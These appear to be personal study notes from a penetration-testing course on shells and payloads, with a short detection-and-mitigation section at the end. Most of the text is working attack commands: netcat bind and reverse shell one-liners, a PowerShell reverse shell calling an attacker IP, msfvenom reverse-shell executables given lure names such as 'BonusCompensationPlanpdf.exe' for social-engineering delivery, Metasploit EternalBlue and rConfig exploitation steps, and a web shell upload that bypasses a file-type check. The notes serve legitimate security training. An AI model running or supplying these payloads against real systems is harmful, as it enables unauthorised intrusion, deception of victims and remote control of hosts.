# Shell & Payloads

## 1. Bind Shells

**Concept:** The *target* Listens; the attacker connects to the target's IP:port.

![image.png](Shell%20&%20Payloads/image.png)

- Attacker = client, Target = server.
- Challenges: listener must already be running (or you must start one), strict inbound firewall/NAT rules on network edges, OS firewalls block unsolicited inbound connections.
- Bind shells are easier to detect/block than reverse shells since they require an *inbound* connection.

**Basic Netcat test session (no shell yet, just text pipe):**

```bash
# Server (target)
nc -lvnp 7777

# Client (attacker)
nc -nv <target_ip> 7777
```

**Actual bind shell (serves /bin/bash over the socket):**

```bash
# Server (target)
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc -l 10.129.41.200 7777 > /tmp/f

# Client (attacker)
nc -nv 10.129.41.200 7777
```

---

## Reverse Shells

**Concept:** The *attacker* runs the listener; the target initiates the outbound connection (attack box = server, target = client).

![image.png](Shell%20&%20Payloads/image%201.png)

- Preferred in practice — outbound connections are more likely to be overlooked/allowed by firewalls.
- Triggered via vulnerabilities: unrestricted file upload, command injection, etc.
- Reference: [Reverse Shell Cheat Sheet (PayloadsAllTheThings)](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- Common ports used: 443 (HTTPS) — less likely blocked outbound, though L7/DPI firewalls can still catch it.

**Windows PowerShell reverse shell one-liner:**

```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.14.158',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

- Netcat listener: `sudo nc -lvnp 443`

---

---

## Metasploit Framework (MSF)

Automated exploitation framework

**Launch:**

```bash
sudo msfconsole
```

**Workflow:**

1. Enumerate target (e.g., `nmap -sC -sV -Pn <ip>`) to identify OS/services.
2. Search for matching modules: `search smb`
3. Look for service in Metasploit and check if version apply
4. May run a exploit/check scripts to first check if possible then actually run them.
5. Select module: `use <number or path>`
6. View/set options: `options`, `set RHOSTS ...`, `set SMBUser ...`, `set SMBPass ...`, `set LHOST ...`
7. Run: `exploit`
8. Interact with **Meterpreter** shell (`meterpreter >`); drop to native shell with `shell`.

**Example — psexec module options:** `RHOSTS`, `RPORT`, `SHARE` (e.g. `ADMIN$`), `SMBUser`, `SMBPass`, `SMBDomain`; payload options `LHOST`, `LPORT`, `EXITFUNC`.

**Meterpreter** = stealthy in-memory DLL-injection payload; supports file transfer, command execution, keylogging, process/service management, etc.

---

## MSFvenom (Payload Crafting)

Used when there's no direct network access to exploit, you need to use social Eng to find a way to send the file or get the victim to access the file.

**List available payloads:**

```bash
msfvenom -l payloads
```

### Staged vs. Stageless Payloads

| Type | Description | Naming Convention |
| --- | --- | --- |
| **Staged** | Sends a small stager first, which then downloads/executes the rest over the network. Uses less initial space but needs stable connection. | Slashes separate stages, e.g. `linux/x86/shell/reverse_tcp`, `windows/meterpreter/reverse_tcp` |
| **Stageless** | Entire payload sent at once — no separate stage. Better for low-bandwidth/high-latency or stealth (less network chatter). | Combined into one segment, e.g. `linux/zarch/meterpreter_reverse_tcp`, `windows/meterpreter_reverse_tcp` |

### Building payloads

**Linux ELF stageless reverse shell:**

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.113 LPORT=443 -f elf > createbackup.elf
```

**Windows EXE stageless reverse shell:**

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.113 LPORT=443 -f exe > BonusCompensationPlanpdf.exe
```

| Flag | Meaning |  |
| --- | --- | --- |
| `-p` | Payload to use |  |
| `LHOST` / `LPORT` | Callback address/port |  |
| `-f` | Output format (elf, exe, etc.) |  |
| `>` | Output file |  |

**Delivery vectors:** email attachment or anything via Social Engineering

**Catch the shell:**

```bash
sudo nc -lvnp 443
```

---

## Infiltrating Windows

### Notable Windows Vulnerabilities

| Vuln | Notes |
| --- | --- |
| **MS08-067** | SMB flaw; exploited by Conficker worm and Stuxnet |
| **EternalBlue (MS17-010)** | NSA/Shadow Brokers leak; SMBv1 RCE; used in WannaCry & NotPetya; ~200k hosts infected (2017) |
| **PrintNightmare** | RCE in Windows Print Spooler; low-priv → SYSTEM via malicious printer driver |
| **BlueKeep (CVE-2019-0708)** | RDP protocol RCE, Windows 2000–Server 2008 R2 |
| **SIGRed (CVE-2020-1350)** | Windows DNS server flaw; can lead to Domain Admin |
| **SeriousSam (CVE-2021-36934)** | Improper permissions on `C:\Windows\system32\config`; SAM database exposure |
| **Zerologon (CVE-2020-1472)** | Netlogon (MS-NRPC) crypto flaw; ~256 guesses to compromise domain controller |

### Example Compromise Walkthrough (EternalBlue)

```bash
nmap -v -A <target>                      #enumerate, confirm Windows Server 2016
```

```
msf6 > use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS <target>
run                                       # confirm vulnerable
```

```
msf6 > search eternal
use exploit/windows/smb/ms17_010_psexec
set RHOSTS <target>
set LHOST <attacker_ip>
exploit                                  # → SYSTEM-level Meterpreter session
```

Drop to native shell: `meterpreter > shell` → `C:\Windows\system32>` (cmd) or `PS C:\...>` (PowerShell).

### CMD vs. PowerShell

Powerashell is newer and better only use cmd with powershell is not an option. Still can get the job done. Poweshell does log command history.

---

## Infiltrating Unix/Linux

Over 70% of web servers run Unix-based systems (W3Techs).

And there are some key vulnerabilities

### Example: rConfig 3.9.6 Exploitation (Old service version)

```bash
nmap -sC -sV <target>     # reveals CentOS, Apache 2.4.6, PHP 7.2.34, rConfig login page
```

```
msf6 > use exploit/linux/http/rconfig_vendors_auth_file_upload_rce
exploit
```

- Result: Meterpreter shell as the web service user (e.g., `apache`).

### Spawning a TTY Shell (from a non-interactive shell)

```bash
python -c 'import pty; pty.spawn("/bin/sh")'
```

Gives a proper prompt and access to commands like `su`/`sudo` that need a TTY.

---

## Spawning Interactive Shells

Useful when Python isn't available, you need to see what services are available and use it to create a great shell for you.

| Method | Command |
| --- | --- |
| Direct shell | `/bin/sh -i` |
| Perl | `perl -e 'exec "/bin/sh";'` |
| Ruby | `ruby: exec "/bin/sh"` (from script) |
| Lua | `lua: os.execute('/bin/sh')` (from script) |
| AWK | `awk 'BEGIN {system("/bin/sh")}'` |
| Find (search+exec) | `find / -name <file> -exec /bin/awk 'BEGIN {system("/bin/sh")}' \;` |
| Find (direct exec) | `find . -exec /bin/sh \; -quit` |
| Vim | `vim -c ':!/bin/sh'`  |

**Check permissions once shell is stable:**

```bash
ls -la <path/to/file>
sudo -l
```

`sudo -l` requires a stable interactive shell to return output.

---

## Web Shells

**Web shell** = browser-based interface to execute commands on a web server's underlying OS, where via HTTP requests you can send OS commands in order to make the Server programming language interact with the OS) 

---

## Laudanum Web Shells

[https://github.com/jbarcia/Web-Shells](https://github.com/jbarcia/Web-Shells)

Its a GItHub Repo that contains many great shell for different cases( such as programming lenguages that you may use in pentestes) 

But you may just download it via apt and get all the possible payloads you may need.

```bash
sudo apt install laudanum
```

![image.png](Shell%20&%20Payloads/image%202.png)

- Location: `/usr/share/laudanum`
- Must edit files to insert your **attacker IP** before use (e.g., `allowedIps` variable).

**Workflow:**

1. `cp /usr/share/laudanum/aspx/shell.aspx /home/tester/demo.aspx`
2. Edit IP allowlist.
3. Upload via target app's file upload function.
4. Navigate to uploaded shell path (e.g., `status.inlanefreight.local//files/demo.aspx`).
5. Issue OS commands (e.g., `systeminfo`) via the web UI.

---

## Antak Web Shell (ASPX)

**ASPX** = file type for Microsoft's ASP.NET Framework; web shells written in ASPX let you control the underlying Windows OS.

**Antak** — Webshells repos for ASPX

- Location: `/usr/share/nishang/Antak-WebShell/antak.aspx`
- Where you can upload the files easily, however you need to change some factors such as username/password (protects shell from random discovery).
- 

---

## PHP Web Shells

PHP = most popular server-side language mainly used for Linux Server systems (around 70% off all cases)

One great repo for PHP shell is WhiteWinterWolf’s:
 https://github.com/WhiteWinterWolf/wwwolf-php-webshell

![image.png](Shell%20&%20Payloads/image%203.png)

### Sometimes is possible o be blocked by file type:

Using **WhiteWinterWolf's PHP Web Shell**, target rConfig's "Add Vendor" logo upload (normally restricted to image types).

**You may bypass via Burp Suite:**

Example from module:

1. Attempt upload of `.php` file via vendor logo browse button (intercepted by Burp).
2. In the intercepted POST request, change `Content-Type` header from `application/x-php` to `image/gif`.
3. Forward the request(s) — bypasses server-side file type check.
4. Confirm success (e.g., "Added new vendor ... to Database", broken image icon since it's not really an image).
5. Navigate to uploaded shell, e.g.: `/images/vendor/connect.php`
6. Execute OS commands through the browser (non-interactive shell).

### Web Shell Considerations

- Apps may auto-delete uploaded files after a period.
- Limited interactivity: no persistent state, command chaining (`&&`) may fail, slower enumeration.
- Higher risk of leaving forensic evidence.
- Best practice: use web shell to pivot to a reverse shell, then delete the uploaded payload.
- Document everything: methods tried, file names/paths, upload locations, and include file hashes (MD5/SHA1) in reports as proof/attribution.

---

## Quick Reference — Key Commands

```bash
# Bind shell (target-side)
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc -l <ip> <port> > /tmp/f

# Reverse shell (Linux one-liner)
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc <attacker_ip> <port> > /tmp/f

# Netcat listener
nc -lvnp <port>
sudo nc -lvnp 443

# MSFvenom stageless payloads
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<ip> LPORT=<port> -f elf > out.elf
msfvenom -p windows/shell_reverse_tcp LHOST=<ip> LPORT=<port> -f exe > out.exe

# Spawn TTY
python -c 'import pty; pty.spawn("/bin/sh")'

# Nmap OS detection
sudo nmap -v -O <target>
sudo nmap -v <target> --script banner.nse
```

# Detection & Prevention

**MITRE ATT&CK tactics relevant to shells/payloads:** 
Initial Access Finding a way to compromise the host, and exploiting that functionality
Execution Making that payload run, and not jsut sitting there.
Command & Control Maintaining access, often over common ports/protocols like HTTP/S, DNS, or even chat apps).

A great way to verify is by weird network activity.

![image.png](Shell%20&%20Payloads/image%204.png)

**What to watch for:**

- File uploads on web apps (check app logs, AV, firewalls)
- Suspicious non-admin activity (e.g., `whoami`, unusual SMB shares)
- Anomalous network traffic (odd ports like 4444, unusual heartbeats, bulk requests) — spotted via NetFlow, SIEM, packet inspection

**End device protection:** Keep AV/Defender and firewalls enabled on all profiles, patch promptly, and monitor endpoints — human error (phishing/malicious files) is the top attack vector.

**Key mitigations:**

- Application sandboxing
- Least privilege permissions
- Host segmentation & hardening (STIG, DMZ placement)
- Firewalls (physical & app-layer) with strict inbound/outbound rules

**Takeaway:** No single control stops attacks — a defense-in-depth strategy combining visibility, hardening, and monitoring is essential.

## Eternal Blue

Its a RCE for code execution due to SMBV1 protocol implementation itself.

```bash
msfconsole
>> exploit/windows/smb/ms17_010_psexec
```

How does the scan looks like:

```bash
$nmap -A 172.16.1.13

Starting Nmap 7.92 ( https://nmap.org ) at 2022-11-11 03:17 EST
Nmap scan report for 172.16.1.13
Host is up (0.069s latency).
Not shown: 996 closed tcp ports (conn-refused)
PORT    STATE SERVICE      VERSION
80/tcp  open  http         Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-title: 172.16.1.13 - /
135/tcp open  msrpc        Microsoft Windows RPC
139/tcp open  netbios-ssn  Microsoft Windows netbios-ssn
**445/tcp open  microsoft-ds Windows Server 2016 Standard 14393 microsoft-ds
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows**

Host script results:
|_clock-skew: mean: 2h39m59s, deviation: 4h37m07s, median: 0s
| smb2-time: 
|   date: 2022-11-11T08:17:26
|_  start_date: 2022-11-11T07:24:16
|_nbstat: NetBIOS name: SHELLS-WINBLUE, NetBIOS user: <unknown>, NetBIOS MAC: 00:50:56:b9:df:72 (VMware)
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb-os-discovery: 
|   OS: Windows Server 2016 Standard 14393 (Windows Server 2016 Standard 6.3)
|   Computer name: SHELLS-WINBLUE
|   NetBIOS computer name: SHELLS-WINBLUE\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2022-11-11T00:17:26-08:00
```

Eternal blue can affect the following versions:

- Windows Vista SP2
- Windows Server 2008 SP2 and Server 2008 R2 SP1
- Windows 7 SP1
- Windows 8.1 / Windows RT 8.1
- Windows Server 2012 and Server 2012 R2
- Windows 10 (initial release through the 1607 build)
- Windows Server 2016

SMBv1 are shipped with this version, and if SMBv1 is on. Likely for this Windows versions, than it can very likely be exploited.

However, if SMBv1 isn't running (or port 445 is blocked/filtered entirely), there's no vulnerable service listening for the exploit to hit, so EternalBlue has nothing to attack.